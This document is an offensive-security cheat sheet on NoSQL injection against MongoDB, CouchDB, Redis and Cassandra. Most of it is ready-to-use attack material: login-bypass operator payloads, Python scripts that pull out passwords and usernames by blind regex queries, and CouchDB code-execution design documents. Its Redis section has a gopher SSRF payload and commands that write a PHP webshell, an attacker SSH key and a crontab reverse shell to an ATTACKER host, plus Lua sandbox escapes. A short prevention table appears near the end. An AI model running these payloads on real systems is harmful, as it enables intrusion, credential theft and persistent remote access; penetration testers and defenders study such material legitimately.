# NoSQL Injection

## Summary

NoSQL injection exploits query language weaknesses in non-relational databases (MongoDB, CouchDB, Redis, Cassandra) to bypass authentication, extract data, or achieve remote code execution. Unlike SQL injection, NoSQL injection often abuses JSON-based query operators, JavaScript evaluation contexts, and protocol-level commands. The attack surface varies significantly by database engine and application language.

## Tools

| Tool | Description | Usage |
|------|-------------|-------|
| [NoSQLMap](https://github.com/codingo/NoSQLMap) | Automated NoSQL injection scanner | `python nosqlmap.py` |
| [nosqli](https://github.com/Charlie-belmer/nosqli) | Go-based NoSQL injection CLI | `nosqli scan -t http://target/login` |
| [mongosh](https://www.mongodb.com/docs/mongodb-shell/) | MongoDB shell for manual testing | `mongosh mongodb://target:27017` |
| [redis-cli](https://redis.io/docs/connect/cli/) | Redis command-line interface | `redis-cli -h target -p 6379` |
| [Burp Suite](https://portswigger.net/burp) | Intercept/modify JSON payloads | Proxy-based testing |

## MongoDB Injection

MongoDB is the most commonly targeted NoSQL database. Injection occurs when user input is passed directly into query objects without sanitization.

### Operator Injection

MongoDB query operators start with `$` and can be injected via JSON body parameters or HTTP query strings.

#### Authentication Bypass

```json
// Normal login request
POST /login
{"username": "admin", "password": "password123"}

// Injection: bypass password check
// $ne (not equal) — password is "not equal to" empty string = true for any password
{"username": "admin", "password": {"$ne": ""}}

// $gt (greater than) — password greater than empty string = true
{"username": "admin", "password": {"$gt": ""}}

// Bypass both username and password
{"username": {"$ne": ""}, "password": {"$ne": ""}}

// $exists — field exists check
{"username": "admin", "password": {"$exists": true}}

// Return first user (often admin)
{"username": {"$gt": ""}, "password": {"$gt": ""}}

// $in operator
{"username": {"$in": ["admin", "administrator", "root"]}, "password": {"$ne": ""}}
```

#### HTTP Query String Injection

```
# URL-encoded operator injection
GET /search?username=admin&password[$ne]=

# Same as: {"username": "admin", "password": {"$ne": ""}}

GET /search?username[$gt]=&password[$gt]=
GET /search?username[$ne]=toto&password[$ne]=toto
GET /search?username[$regex]=admin&password[$ne]=
GET /search?username[$exists]=true&password[$exists]=true
```

#### Express.js / Body Parser Exploitation

```
# Content-Type: application/x-www-form-urlencoded
username=admin&password[$ne]=anything

# Content-Type: application/json
{"username": "admin", "password": {"$ne": ""}}
```

### Data Extraction

#### Using $regex for Blind Extraction

Extract data character by character using regex matching:

```python
import requests
import string

url = "http://target/login"
chars = string.ascii_letters + string.digits + string.punctuation
extracted = ""

# Extract password character by character
while True:
    found = False
    for c in chars:
        # Escape regex special chars
        escaped = c
        if c in r'\.+*?^${}()|[]':
            escaped = '\\' + c
        
        payload = {
            "username": "admin",
            "password": {"$regex": f"^{extracted}{escaped}"}
        }
        r = requests.post(url, json=payload)
        
        if "Welcome" in r.text or r.status_code == 302:
            extracted += c
            found = True
            print(f"Found: {extracted}")
            break
    
    if not found:
        break

print(f"Password: {extracted}")
```

#### Extracting Field Names

```json
// Check if a field exists
{"username": "admin", "secret_field": {"$exists": true}}

// Extract field names via error messages or timing
// Try common field names: password, passwd, pass, token, secret, apiKey, api_key
```

#### Using $where for Data Exfiltration

```json
// $where accepts JavaScript — powerful but dangerous
{"$where": "this.username == 'admin' && this.password.length > 5"}

// Time-based blind extraction
{"$where": "if(this.username=='admin' && this.password[0]=='a'){sleep(5000)}"}

// Enumerate users
{"$where": "return true"}
```

### JavaScript Injection in $where

```json
// Execute arbitrary JavaScript
{"$where": "function(){return true}"}

// Read other collections (if permissions allow)
{"$where": "db.users.find().forEach(function(u){/* exfil */})"}

// Denial of Service
{"$where": "while(true){}"}

// $where with string injection
// If query is: db.users.find({$where: "this.username == '" + input + "'"})
// Input: a']); return true; var x=['a
// Results in: this.username == 'a']); return true; var x=['a'
```

### MongoDB Aggregation Pipeline Injection

```json
// If user input reaches $lookup or other stages
{"$lookup": {"from": "sensitive_collection", "localField": "_id", "foreignField": "user_id", "as": "leaked"}}

// $group extraction
{"$group": {"_id": "$password"}}
```

### MongoDB Object ID Prediction

```
MongoDB ObjectIDs contain:
- 4 bytes: timestamp (Unix epoch)
- 5 bytes: random value (per process)
- 3 bytes: incrementing counter

If you can get one ObjectID, you can predict nearby ones:
- Same second: increment the counter
- Same process: random bytes are constant

Tool: https://github.com/andresriancho/mongo-objectid-predict
```

## CouchDB Injection

CouchDB uses a REST API with JSON documents. Injection targets views, the Mango query language, and administrative endpoints.

### Authentication Bypass

```bash
# CouchDB REST API — if exposed without auth
curl http://target:5984/_all_dbs
curl http://target:5984/database/_all_docs?include_docs=true

# Default credentials
admin:admin
admin:password
# Or no auth required (admin party mode)
```

### Mango Query Injection

```json
// CouchDB Mango queries use the same operators as MongoDB
POST /database/_find
{
    "selector": {
        "username": "admin",
        "password": {"$ne": ""}
    }
}

// $regex extraction
POST /database/_find
{
    "selector": {
        "username": "admin",
        "password": {"$regex": "^a"}
    }
}

// $gt / $gte
POST /database/_find
{
    "selector": {
        "username": {"$gt": null},
        "password": {"$gt": null}
    },
    "fields": ["username", "password"]
}
```

### View Injection

```javascript
// If user input reaches a CouchDB view's map function
// Injecting into: emit(doc.field, USER_INPUT)
// Input: null); /* malicious code */ emit(doc._id,

// Design document manipulation (if writable)
PUT /database/_design/evil
{
    "views": {
        "dump": {
            "map": "function(doc) { emit(doc._id, doc); }"
        }
    }
}
// Access: GET /database/_design/evil/_view/dump
```

### CouchDB RCE via Design Documents

```json
// If you can create/modify design documents:
PUT /database/_design/cmd
{
    "views": {
        "exec": {
            "map": "function(doc) { var result = require('child_process').execSync('id').toString(); emit(result, 1); }"
        }
    }
}
// Trigger: GET /database/_design/cmd/_view/exec
// Note: requires Erlang's allow_jsonp or specific CouchDB version configs
```

## Redis Injection

Redis is an in-memory key-value store. Injection often occurs through SSRF, protocol smuggling, or direct unauthenticated access.

### Direct Access (No Auth)

```bash
# Check for unauthenticated access
redis-cli -h target -p 6379
> INFO
> KEYS *
> GET session:admin
> CONFIG GET *
```

### SSRF via RESP Protocol

Redis uses a simple text protocol (RESP) that can be injected via SSRF:

```bash
# Generate RESP payload for gopher:// SSRF
# Redis protocol format:
# *<number of args>\r\n$<len of arg>\r\n<arg>\r\n...

# Write SSH key via Redis
gopher://127.0.0.1:6379/_*4%0d%0a$6%0d%0aCONFIG%0d%0a$3%0d%0aSET%0d%0a$3%0d%0adir%0d%0a$11%0d%0a/root/.ssh/%0d%0a*4%0d%0a$6%0d%0aCONFIG%0d%0a$3%0d%0aSET%0d%0a$10%0d%0adbfilename%0d%0a$15%0d%0aauthorized_keys%0d%0a*3%0d%0a$3%0d%0aSET%0d%0a$7%0d%0asshblob%0d%0a$<len>%0d%0a<ssh_public_key>%0d%0a*1%0d%0a$4%0d%0aSAVE%0d%0a
```

### File Write via Redis

```bash
# Write webshell
redis-cli -h target
CONFIG SET dir /var/www/html/
CONFIG SET dbfilename shell.php
SET payload "<?php system($_GET['cmd']); ?>"
SAVE

# Write SSH authorized_keys
CONFIG SET dir /root/.ssh/
CONFIG SET dbfilename authorized_keys
SET sshkey "\n\nssh-rsa AAAA...your_key...== attacker@box\n\n"
SAVE

# Write crontab
CONFIG SET dir /var/spool/cron/crontabs/
CONFIG SET dbfilename root
SET cronpayload "\n\n* * * * * bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'\n\n"
SAVE
```

### Redis Lua Scripting RCE

```bash
# Execute Lua scripts (Redis 2.6+)
redis-cli -h target EVAL "return redis.call('INFO')" 0

# Lua sandbox escape (older Redis versions)
redis-cli -h target EVAL "local io_l = package.loadlib('/usr/lib/x86_64-linux-gnu/liblua5.1.so.0','luaopen_io');local io = io_l();local f = io.popen('id','r');local res = f:read('*a');f:close();return res" 0

# Redis Module RCE (Redis 4.0+)
# Load malicious module: https://github.com/n0b0dyCN/redis-rogue-server
redis-cli -h target MODULE LOAD /tmp/exp.so
redis-cli -h target system.exec "id"
```

### Redis Replication RCE

```bash
# Redis rogue server attack (Redis 4.x-5.x)
# Use redis-rogue-server to load a malicious module via replication
python3 redis-rogue-server.py --rhost target --rport 6379 --lhost attacker --lport 21000
```

## Cassandra Injection

Cassandra uses CQL (Cassandra Query Language), which is similar to SQL but with restrictions.

### CQL Injection

```sql
-- If user input is concatenated into CQL queries:
-- SELECT * FROM users WHERE username = 'INPUT' AND password = 'INPUT'

-- Bypass:
-- Username: admin' --
-- This comments out the password check (if CQL driver supports --)

-- Alternative: use ALLOW FILTERING
-- Username: ' OR username='admin' ALLOW FILTERING --
```

### Blind CQL Injection

```sql
-- Cassandra has limited function support, making blind injection harder
-- But timing attacks may work:
-- Username: admin' AND token(username) > token('') --
```

## GraphQL + NoSQL

When GraphQL resolvers use MongoDB/NoSQL backends:

```graphql
# GraphQL query with NoSQL operator injection
query {
  login(username: "admin", password: "{\"$ne\": \"\"}") {
    token
  }
}

# Or via variables
query Login($user: String!, $pass: JSON!) {
  login(username: $user, password: $pass) {
    token
  }
}
# Variables: {"user": "admin", "pass": {"$ne": ""}}

# Introspection to find injectable fields
query {
  __schema {
    types {
      name
      fields {
        name
        args { name type { name } }
      }
    }
  }
}
```

## NoSQL Injection by Application Language

### PHP

```php
// Vulnerable pattern: using $_GET/$_POST directly in MongoDB query
$user = $_POST['username'];
$pass = $_POST['password'];
$query = array("username" => $user, "password" => $pass);
$cursor = $collection->find($query);

// Attack: send password[$ne]= via POST
// PHP converts password[$ne] to array("$ne" => "")
// Resulting query: {"username": "admin", "password": {"$ne": ""}}

// Content-Type: application/x-www-form-urlencoded
// username=admin&password[$ne]=&password[$gt]=
```

### Python (PyMongo)

```python
# Vulnerable pattern
user = request.json.get('username')
passwd = request.json.get('password')
result = db.users.find_one({"username": user, "password": passwd})

# Attack: send JSON with operators
# {"username": "admin", "password": {"$ne": ""}}

# If using url params (Flask):
# /login?username=admin&password[$ne]=
# request.args converts to: {"username": "admin", "password": {"$ne": ""}}
# Only if using request.args.to_dict(flat=False) or similar
```

### Node.js (Express + Mongoose)

```javascript
// Vulnerable pattern — direct use of req.body
app.post('/login', (req, res) => {
    User.findOne({
        username: req.body.username,
        password: req.body.password
    });
});

// Attack: JSON body with operators
// {"username": "admin", "password": {"$gt": ""}}

// Express with qs (default) parses nested objects from query strings:
// GET /login?username=admin&password[$ne]=
// req.query = {username: "admin", password: {"$ne": ""}}

// Also vulnerable: using $where with string concatenation
User.find({$where: `this.username == '${req.body.username}'`});
// Input: ' || 1==1 || '
```

## Prevention

| Technique | Description |
|-----------|-------------|
| Input validation | Whitelist expected types — reject objects/arrays when strings are expected |
| Parameterized queries | Use `$eq` explicitly: `{"password": {"$eq": user_input}}` |
| Cast to string | `String(req.body.password)` before passing to query |
| Disable `$where` | Avoid JavaScript evaluation in queries entirely |
| mongo-sanitize | npm package that strips `$` from input keys |
| Principle of least privilege | Database user should have minimal permissions |
| Disable external access | Bind MongoDB to 127.0.0.1, require authentication |

## Automation Scripts

### Blind Boolean Extraction (MongoDB)

```python
import requests
import string

url = "http://target/api/login"
charset = string.ascii_lowercase + string.digits + string.punctuation

def check(payload):
    r = requests.post(url, json=payload)
    return r.status_code == 200 or "success" in r.text.lower()

# Extract username length
for i in range(1, 50):
    payload = {"username": {"$regex": f".{{{i}}}"}, "password": {"$ne": ""}}
    if not check(payload):
        print(f"Username length: {i-1}")
        break

# Extract username
extracted = ""
for pos in range(20):
    for c in charset:
        esc = '\\' + c if c in r'\.+*?^${}()|[]' else c
        payload = {"username": {"$regex": f"^{extracted}{esc}"}, "password": {"$ne": ""}}
        if check(payload):
            extracted += c
            print(f"Username: {extracted}")
            break
```

### Dump All Users (MongoDB)

```python
import requests

url = "http://target/api/login"
users = []

# Get all usernames using $nin (not in) to skip already found
while True:
    payload = {
        "username": {"$nin": users, "$ne": ""},
        "password": {"$ne": ""}
    }
    r = requests.post(url, json=payload, allow_redirects=False)
    if r.status_code == 302 or "Welcome" in r.text:
        # Extract username from response
        username = extract_username(r)  # implement based on app
        users.append(username)
        print(f"Found user: {username}")
    else:
        break

print(f"Total users found: {len(users)}")
```

## References

- [PayloadsAllTheThings - NoSQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection)
- [HackTricks - NoSQL Injection](https://book.hacktricks.wiki/en/pentesting-web/nosql-injection.html)
- [OWASP Testing Guide - NoSQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection)
- [MongoDB Security Checklist](https://www.mongodb.com/docs/manual/administration/security-checklist/)
- [Redis Security](https://redis.io/docs/management/security/)
- [NoSQLMap](https://github.com/codingo/NoSQLMap)
- [Hacktricks - Redis RCE](https://book.hacktricks.wiki/en/network-services-pentesting/6379-pentesting-redis.html)
